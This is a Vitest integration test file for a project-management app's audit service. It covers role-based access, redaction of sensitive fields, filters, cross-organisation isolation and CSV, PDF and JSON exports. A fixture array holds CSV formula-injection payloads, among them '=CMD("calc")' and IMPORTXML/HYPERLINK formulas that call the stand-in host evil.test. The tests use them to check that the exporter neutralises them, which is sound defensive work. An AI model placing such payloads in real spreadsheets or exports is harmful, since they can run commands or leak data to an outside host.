import { IDBFactory, IDBKeyRange } from 'fake-indexeddb';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import {
  DEMO_ADMIN_USER_ID,
  DEMO_MANAGER_USER_ID,
  DEMO_MEMBER_USER_ID,
  DEMO_ORG_ID,
  DEMO_PROJECT_ID,
  DEMO_TASK_IDS,
  createAppContainer,
  type AppCompositionContainer,
} from '@/app/composition';
import { InMemoryEphemeralSessionPointer } from '@/modules/authentication/infrastructure/session/ephemeral-session-pointer';
import { PERMISSION_CODES, PERMISSION_SCOPE_TYPES, asDenyRuleId } from '@/modules/authorization';
import { asOrganizationMemberId } from '@/modules/organizations';
import { PROJECT_STATUSES } from '@/modules/projects';
import { AuthorizationError, NotFoundError } from '@/shared/errors';
import {
  MEMBERSHIP_STATUSES,
  ORGANIZATION_ROLES,
  SYSTEM_ACTOR_ID,
  asAuditEventId,
  asCorrelationId,
  asEntityId,
  asIsoDateTime,
  asOrganizationId,
  asProjectId,
  asUserId,
} from '@/shared/kernel';
import { REDACTED_VALUE, createLogger, createMemoryLogSink } from '@/shared/logging';
import { PMS_DATABASE_NAME, ensureDatabaseOpen } from '@/shared/persistence';
import {
  AUDIT_CATEGORIES,
  AUDIT_EXPORT_FORMATS,
  AUDIT_RESULTS,
  type AuditExportPayload,
} from '../../index';

const FIXED_NOW = asIsoDateTime('2026-05-15T14:30:00.000Z');
const EARLIER_DATE = asIsoDateTime('2026-05-01T09:00:00.000Z');
const LATER_DATE = asIsoDateTime('2026-05-20T18:00:00.000Z');

const UNMANAGED_PROJECT_ID = asProjectId('88888888-8888-4888-8888-888888888811');
const SECOND_MANAGER_USER_ID = asUserId('88888888-8888-4888-8888-888888888822');
const ORG_B_ID = asOrganizationId('99999999-9999-4999-8999-999999999301');
const ORG_B_ADMIN_ID = asUserId('99999999-9999-4999-8999-999999999302');

const FORMULA_INJECTION_VALUES = [
  '=CMD("calc")',
  '+1+1',
  '-2*3',
  '@SUM(A1:A5)',
  '\t=IMPORTXML("http://evil.test","//a")',
  '\r=HYPERLINK("http://evil.test","x")',
  '   =1+1',
] as const;

describe('AuditService — Integration, Scenario 14 RBAC+ABAC, Sanitization & Exporters (F11-T05)', () => {
  let container: AppCompositionContainer;

  beforeEach(async () => {
    const logger = createLogger({ minLevel: 'warn', sink: createMemoryLogSink() });
    container = createAppContainer({
      logger,
      ephemeralSessionPointer: new InMemoryEphemeralSessionPointer(),
      dbOptions: {
        databaseName: `${PMS_DATABASE_NAME}_audit_int_${crypto.randomUUID()}`,
        indexedDB: new IDBFactory(),
        IDBKeyRange,
      },
      now: () => FIXED_NOW,
    });
    await ensureDatabaseOpen(container.db);
    await container.seedDemoOrganization(FIXED_NOW);
  });

  afterEach(async () => {
    if (container.db.isOpen()) {
      container.db.close();
    }
    await container.db.delete();
  });

  it('enforces Scenario 14 (ADMIN org-wide, MANAGER strictly managed projects, MEMBER blocked) and defensive redaction on detail view', async () => {
    await container.repositories.projects.projects.save({
      id: UNMANAGED_PROJECT_ID,
      organizationId: DEMO_ORG_ID,
      name: 'Projeto Confidencial Nao Gerido',
      status: PROJECT_STATUSES.ACTIVE,
      ownerUserId: DEMO_ADMIN_USER_ID,
      inactivityThresholdDays: 7,
      createdByUserId: DEMO_ADMIN_USER_ID,
      createdAt: FIXED_NOW,
      updatedAt: FIXED_NOW,
    });

    // Manager without any managed project
    await container.repositories.users.users.save({
      id: SECOND_MANAGER_USER_ID,
      email: 'gestor-sem-projeto@demo.local',
      displayName: 'Gestor Sem Projeto',
      acceptedTermsAt: FIXED_NOW,
      emailVerifiedSimulated: true,
      createdAt: FIXED_NOW,
      updatedAt: FIXED_NOW,
    });
    await container.repositories.organizations.organizationMembers.save({
      id: asOrganizationMemberId(crypto.randomUUID()),
      organizationId: DEMO_ORG_ID,
      userId: SECOND_MANAGER_USER_ID,
      role: ORGANIZATION_ROLES.MANAGER,
      status: MEMBERSHIP_STATUSES.ACTIVE,
      joinedAt: FIXED_NOW,
      updatedAt: FIXED_NOW,
    });

    const managedEventId = asAuditEventId(crypto.randomUUID());
    const unmanagedEventId = asAuditEventId(crypto.randomUUID());
    const orgWideEventId = asAuditEventId(crypto.randomUUID());

    await container.repositories.audit.auditEvents.append({
      id: managedEventId,
      organizationId: DEMO_ORG_ID,
      actorId: DEMO_MANAGER_USER_ID,
      projectId: DEMO_PROJECT_ID,
      occurredAt: FIXED_NOW,
      category: AUDIT_CATEGORIES.FEEDBACK,
      eventType: 'feedback.internal_note.created',
      resourceType: 'FeedbackInternalNote',
      resourceId: crypto.randomUUID(),
      before: {
        passwordHash: 'secret-hash-123',
        salt: 'salt-xyz',
        nested: {
          token: 'jwt-secret-token',
          internalNoteId: 'note-uuid-1',
        },
        body: 'Texto privado da nota interna',
      },
      after: {
        content: 'Conteudo interno restrito',
        publicTitle: 'Titulo visivel',
      },
      justification: 'Auditoria de nota interna',
      result: AUDIT_RESULTS.SUCCESS,
      correlationId: asCorrelationId(crypto.randomUUID()),
    });

    await container.repositories.audit.auditEvents.append({
      id: unmanagedEventId,
      organizationId: DEMO_ORG_ID,
      actorId: DEMO_ADMIN_USER_ID,
      projectId: UNMANAGED_PROJECT_ID,
      occurredAt: FIXED_NOW,
      category: AUDIT_CATEGORIES.PROJECT,
      eventType: 'project.updated',
      resourceType: 'Project',
      resourceId: UNMANAGED_PROJECT_ID,
      result: AUDIT_RESULTS.SUCCESS,
      correlationId: asCorrelationId(crypto.randomUUID()),
    });

    await container.repositories.audit.auditEvents.append({
      id: orgWideEventId,
      organizationId: DEMO_ORG_ID,
      actorId: DEMO_ADMIN_USER_ID,
      occurredAt: FIXED_NOW,
      category: AUDIT_CATEGORIES.ORGANIZATION,
      eventType: 'organization.updated',
      resourceType: 'Organization',
      resourceId: DEMO_ORG_ID,
      result: AUDIT_RESULTS.SUCCESS,
      correlationId: asCorrelationId(crypto.randomUUID()),
    });

    // 1. MEMBER is strictly blocked on list, detail, and export
    await expect(
      container.services.audit.listAuditEvents(DEMO_MEMBER_USER_ID, DEMO_ORG_ID),
    ).rejects.toThrowError(AuthorizationError);
    await expect(
      container.services.audit.getAuditEventDetail(
        DEMO_MEMBER_USER_ID,
        DEMO_ORG_ID,
        managedEventId,
      ),
    ).rejects.toThrowError(AuthorizationError);
    await expect(
      container.services.audit.exportAuditEvents(DEMO_MEMBER_USER_ID, DEMO_ORG_ID, {
        format: AUDIT_EXPORT_FORMATS.JSON,
      }),
    ).rejects.toThrowError(AuthorizationError);

    // 2. MANAGER without managed projects is denied
    await expect(
      container.services.audit.listAuditEvents(SECOND_MANAGER_USER_ID, DEMO_ORG_ID),
    ).rejects.toThrowError(AuthorizationError);

    // 3. DEMO_MANAGER sees ONLY DEMO_PROJECT_ID events, zero leakage of UNMANAGED_PROJECT_ID or org-wide events
    const managerList = await container.services.audit.listAuditEvents(
      DEMO_MANAGER_USER_ID,
      DEMO_ORG_ID,
      { page: 1, pageSize: 50 },
    );
    const managerIds = new Set(managerList.items.map((item) => item.id));
    expect(managerIds.has(managedEventId)).toBe(true);
    expect(managerIds.has(unmanagedEventId)).toBe(false);
    expect(managerIds.has(orgWideEventId)).toBe(false);

    // MANAGER querying unmanaged projectId or inspecting unmanaged/org-wide detail -> AuthorizationError
    await expect(
      container.services.audit.listAuditEvents(DEMO_MANAGER_USER_ID, DEMO_ORG_ID, {
        filters: { projectId: UNMANAGED_PROJECT_ID },
      }),
    ).rejects.toThrowError(AuthorizationError);
    await expect(
      container.services.audit.getAuditEventDetail(
        DEMO_MANAGER_USER_ID,
        DEMO_ORG_ID,
        unmanagedEventId,
      ),
    ).rejects.toThrowError(AuthorizationError);
    await expect(
      container.services.audit.getAuditEventDetail(
        DEMO_MANAGER_USER_ID,
        DEMO_ORG_ID,
        orgWideEventId,
      ),
    ).rejects.toThrowError(AuthorizationError);

    // 4. Defensive redaction in getAuditEventDetail (including nested keys and non-ADMIN body/content)
    const managerDetail = await container.services.audit.getAuditEventDetail(
      DEMO_MANAGER_USER_ID,
      DEMO_ORG_ID,
      managedEventId,
    );
    expect(managerDetail.organizationName).toBe('Organizacao Demonstrativa PMS');
    expect(managerDetail.before?.passwordHash).toBe(REDACTED_VALUE);
    expect(managerDetail.before?.salt).toBe(REDACTED_VALUE);
    expect((managerDetail.before?.nested as Record<string, unknown>)?.token).toBe(REDACTED_VALUE);
    expect((managerDetail.before?.nested as Record<string, unknown>)?.internalNoteId).toBe(
      REDACTED_VALUE,
    );
    expect(managerDetail.before?.body).toBe(REDACTED_VALUE);
    expect(managerDetail.after?.content).toBe(REDACTED_VALUE);
    expect(managerDetail.after?.publicTitle).toBe('Titulo visivel');

    // 5. ADMIN sees all organization + project events
    const adminList = await container.services.audit.listAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { page: 1, pageSize: 50 },
    );
    const adminIds = new Set(adminList.items.map((item) => item.id));
    expect(adminIds.has(managedEventId)).toBe(true);
    expect(adminIds.has(unmanagedEventId)).toBe(true);
    expect(adminIds.has(orgWideEventId)).toBe(true);

    // ExplicitDenyRule blocks MANAGER even on their managed project
    await container.repositories.authorization.explicitDenyRules.save({
      id: asDenyRuleId(crypto.randomUUID()),
      organizationId: DEMO_ORG_ID,
      targetUserId: DEMO_MANAGER_USER_ID,
      permission: PERMISSION_CODES.AUDIT_PROJECT_VIEW,
      scopeType: PERMISSION_SCOPE_TYPES.PROJECT,
      scopeId: asEntityId(DEMO_PROJECT_ID),
      createdByUserId: DEMO_ADMIN_USER_ID,
      createdAt: FIXED_NOW,
      reason: 'Bloqueio temporario de auditoria',
    });
    await expect(
      container.services.audit.listAuditEvents(DEMO_MANAGER_USER_ID, DEMO_ORG_ID),
    ).rejects.toThrowError(AuthorizationError);
  });

  it('supports combinable filters and records audit.queried on page=1 without recursive self-pollution on page>1 or querying audit.queried', async () => {
    const targetEventId = asAuditEventId(crypto.randomUUID());
    const otherDateEventId = asAuditEventId(crypto.randomUUID());

    await container.repositories.audit.auditEvents.append({
      id: targetEventId,
      organizationId: DEMO_ORG_ID,
      actorId: SYSTEM_ACTOR_ID,
      projectId: DEMO_PROJECT_ID,
      occurredAt: FIXED_NOW,
      category: AUDIT_CATEGORIES.TASK,
      eventType: 'task.sla.breached',
      resourceType: 'Task',
      resourceId: DEMO_TASK_IDS.FOUNDATION_TASK,
      justification: 'Alerta_Combinado_Alpha',
      result: AUDIT_RESULTS.FAILURE,
      correlationId: asCorrelationId(crypto.randomUUID()),
    });

    await container.repositories.audit.auditEvents.append({
      id: otherDateEventId,
      organizationId: DEMO_ORG_ID,
      actorId: DEMO_ADMIN_USER_ID,
      projectId: DEMO_PROJECT_ID,
      occurredAt: EARLIER_DATE,
      category: AUDIT_CATEGORIES.TASK,
      eventType: 'task.created',
      resourceType: 'Task',
      resourceId: DEMO_TASK_IDS.KANBAN_FLOW_TASK,
      justification: 'Evento antigo',
      result: AUDIT_RESULTS.SUCCESS,
      correlationId: asCorrelationId(crypto.randomUUID()),
    });

    // Combined filter query (page=1 -> records 1 audit.queried event)
    const filtered = await container.services.audit.listAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      {
        page: 1,
        pageSize: 10,
        filters: {
          category: AUDIT_CATEGORIES.TASK,
          result: AUDIT_RESULTS.FAILURE,
          projectId: DEMO_PROJECT_ID,
          actorId: SYSTEM_ACTOR_ID,
          resourceType: 'Task',
          eventType: 'task.sla.breached',
          searchText: 'Alerta_Combinado_Alpha',
          dateRange: { start: FIXED_NOW, end: LATER_DATE },
        },
      },
    );
    expect(filtered.total).toBe(1);
    expect(filtered.items[0]?.id).toBe(targetEventId);
    expect(filtered.items[0]?.actorDisplayName).toBe('Sistema');

    // Pagination page=2 does NOT append a new audit.queried event
    const queriedSnapshot1 = await container.services.audit.listAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { page: 1, pageSize: 50, filters: { eventType: 'audit.queried' } },
    );
    const countBeforePage2 = queriedSnapshot1.total;
    expect(countBeforePage2).toBe(1);

    await container.services.audit.listAuditEvents(DEMO_ADMIN_USER_ID, DEMO_ORG_ID, {
      page: 2,
      pageSize: 1,
    });

    // Querying eventType='audit.queried' or resourceType='AuditTrail' does NOT self-pollute
    const queriedSnapshot2 = await container.services.audit.listAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { page: 1, pageSize: 50, filters: { resourceType: 'AuditTrail' } },
    );
    expect(queriedSnapshot2.total).toBe(countBeforePage2);
  });

  it('exports sanitized CSV (Formula Injection neutralized), valid PDF 1.4, and JSON, records audit.exported, and enforces cross-org isolation', async () => {
    // 1. Seed Org B event to verify cross-organization isolation
    await container.repositories.organizations.organizations.save({
      id: ORG_B_ID,
      name: 'Org Isolada B',
      slug: 'org-isolada-b',
      isDemo: false,
      createdByUserId: ORG_B_ADMIN_ID,
      createdAt: FIXED_NOW,
      updatedAt: FIXED_NOW,
    });
    const orgBEventId = asAuditEventId(crypto.randomUUID());
    await container.repositories.audit.auditEvents.append({
      id: orgBEventId,
      organizationId: ORG_B_ID,
      actorId: ORG_B_ADMIN_ID,
      occurredAt: FIXED_NOW,
      category: AUDIT_CATEGORIES.ORGANIZATION,
      eventType: 'organization.secret_event',
      resourceType: 'Organization',
      resourceId: ORG_B_ID,
      justification: 'SEGREDO_ORG_B',
      result: AUDIT_RESULTS.SUCCESS,
      correlationId: asCorrelationId(crypto.randomUUID()),
    });

    // 2. Seed Formula Injection payloads + sensitive fields in DEMO_ORG_ID
    for (const payloadValue of FORMULA_INJECTION_VALUES) {
      await container.repositories.audit.auditEvents.append({
        id: asAuditEventId(crypto.randomUUID()),
        organizationId: DEMO_ORG_ID,
        actorId: DEMO_ADMIN_USER_ID,
        projectId: DEMO_PROJECT_ID,
        occurredAt: FIXED_NOW,
        category: AUDIT_CATEGORIES.TASK,
        eventType: 'task.updated',
        resourceType: 'Task',
        resourceId: DEMO_TASK_IDS.FOUNDATION_TASK,
        before: {
          title: payloadValue,
          passwordHash: 'super-secret-hash',
        },
        after: {
          token: 'super-secret-token',
        },
        justification: payloadValue,
        result: AUDIT_RESULTS.SUCCESS,
        correlationId: asCorrelationId(crypto.randomUUID()),
      });
    }

    // 3. CSV export -> Formula Injection neutralized & secrets redacted & Org B excluded
    const csvExport = await container.services.audit.exportAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { format: AUDIT_EXPORT_FORMATS.CSV, filters: { projectId: DEMO_PROJECT_ID } },
    );
    expect(csvExport.mimeType).toBe('text/csv; charset=utf-8');
    expect(csvExport.fileName).toBe('audit-trail-2026-05-15.csv');
    const csvText = new TextDecoder().decode(csvExport.bytes);
    expect(csvText).toContain("'=CMD");
    expect(csvText).toContain("'+1+1");
    expect(csvText).toContain("'-2*3");
    expect(csvText).toContain("'@SUM");
    expect(csvText).toContain("'\t=IMPORTXML");
    expect(csvText).toContain("'\r=HYPERLINK");
    expect(csvText).toContain("'   =1+1");
    expect(csvText).not.toContain('super-secret-hash');
    expect(csvText).not.toContain('super-secret-token');
    expect(csvText).not.toContain('SEGREDO_ORG_B');

    // 4. PDF 1.4 export -> valid header, xref table, %%EOF trailer
    const pdfExport = await container.services.audit.exportAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { format: AUDIT_EXPORT_FORMATS.PDF },
    );
    expect(pdfExport.mimeType).toBe('application/pdf');
    expect(pdfExport.fileName).toBe('audit-trail-2026-05-15.pdf');
    const pdfText = new TextDecoder('latin1').decode(pdfExport.bytes);
    expect(pdfText.startsWith('%PDF-1.4\n')).toBe(true);
    expect(pdfText).toContain('xref\n');
    expect(pdfText).toContain('trailer\n');
    expect(pdfText.trimEnd().endsWith('%%EOF')).toBe(true);
    expect(pdfText).not.toContain('SEGREDO_ORG_B');

    // 5. JSON export -> valid JSON with organization metadata & redacted secrets
    const jsonExport = await container.services.audit.exportAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { format: AUDIT_EXPORT_FORMATS.JSON },
    );
    expect(jsonExport.mimeType).toBe('application/json');
    const parsedJson = JSON.parse(new TextDecoder().decode(jsonExport.bytes)) as AuditExportPayload;
    expect(parsedJson.organizationId).toBe(DEMO_ORG_ID);
    expect(parsedJson.scope).toBe('ORGANIZATION');
    expect(parsedJson.events.some((ev) => ev.id === orgBEventId)).toBe(false);
    expect(
      parsedJson.events.every(
        (ev) => ev.before?.passwordHash === undefined || ev.before.passwordHash === REDACTED_VALUE,
      ),
    ).toBe(true);

    // 6. Verify audit.exported events were recorded (3 exports: CSV, PDF, JSON)
    const exportEvents = await container.services.audit.listAuditEvents(
      DEMO_ADMIN_USER_ID,
      DEMO_ORG_ID,
      { filters: { category: AUDIT_CATEGORIES.EXPORT, eventType: 'audit.exported' } },
    );
    expect(exportEvents.total).toBe(3);

    // Cross-org access attempt throws AuthorizationError / NotFoundError for non-existent org
    await expect(
      container.services.audit.listAuditEvents(DEMO_ADMIN_USER_ID, ORG_B_ID),
    ).rejects.toThrowError(AuthorizationError);
    await expect(
      container.services.audit.getAuditEventDetail(DEMO_ADMIN_USER_ID, DEMO_ORG_ID, orgBEventId),
    ).rejects.toThrowError(NotFoundError);
  });
});
